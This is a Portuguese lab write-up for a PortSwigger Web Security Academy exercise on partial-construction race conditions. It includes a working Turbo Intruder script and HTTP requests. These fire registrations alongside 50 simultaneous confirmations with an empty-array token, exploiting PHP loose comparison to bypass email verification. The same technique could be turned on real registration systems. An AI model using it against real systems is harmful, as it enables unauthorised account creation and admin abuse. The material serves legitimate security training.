# Lab 05 — Partial Construction Race Conditions

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/race-conditions/lab-race-conditions-partial-construction  
**Categoria:** Race Conditions

## Objetivo
Bypassar a verificação de email durante o registro de uma nova conta, aproveitando a janela entre a criação do usuário e a persistência do token de verificação no banco de dados.

## Vulnerabilidade
O fluxo de registro: (1) cria o registro do usuário, (2) gera um token de verificação, (3) salva o token no banco (após um delay). Durante a janela entre a criação (passo 1) e a persistência do token (passo 3), o usuário existe mas o token ainda é `null` no banco. Enviar uma confirmação com array vazio (`token[]=`) resulta em uma comparação PHP entre o token `null` do banco e um array vazio — que pode avaliar como verdadeiro dependendo da implementação.

## Passos para resolver
1. Analise o arquivo `/resources/static/users.js` para entender o endpoint `/confirm?token=`.
2. Teste variações do token:
   - `token=1` → "Incorrect token"
   - `token=` → "Forbidden"
   - `token[]=` → "Invalid token: Array" — INTERESSANTE: aceita array
3. Envie uma requisição de registro para o Turbo Intruder.
4. Configure o script abaixo no Turbo Intruder.
5. Inicie o ataque. Filtre por respostas com status 200.
6. Procure por `"Account registration for user UserX successful"`.
7. Faça login com esse username e a senha usada no registro.
8. Acesse o painel admin e delete `carlos`.

## Payload / Script

**Script Turbo Intruder — partial construction attack:**
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        engine=Engine.BURP2
    )
    
    confirmationReq = '''POST /confirm?token[]= HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: phpsessionid=SEU-SESSION-ID
Content-Length: 0

'''
    
    for attempt in range(20):
        username = 'User' + str(attempt)
        # Fila registro
        engine.queue(target.req, username, gate=str(attempt))
        # Fila 50 confirmações simultâneas
        for i in range(50):
            engine.queue(confirmationReq, gate=str(attempt))
        # Dispara tudo simultaneamente
        engine.openGate(str(attempt))

def handleResponse(req, interesting):
    table.add(req)
```

**Requisição de registro base:**
```
POST /register HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

username=%s&email=test@test.com&password=senha123
```

**Confirmação com array vazio:**
```
POST /confirm?token[]= HTTP/2
```

## Por que funciona
PHP compara `null == []` como verdadeiro em comparações não estritas (`==`). O token no banco é `null` durante a janela entre criação do usuário (passo 1) e persistência do token (passo 3). Enviando 50 requisições de confirmação com `token[]=` (array vazio) simultâneas ao registro, pelo menos uma chega durante essa janela. O servidor compara `null == []` — que PHP avalia como `true` — confirmando o email sem o token real. O single-packet attack garante que as confirmações cheguem praticamente no mesmo instante que o registro, maximizando a chance de acertar a janela parcial.
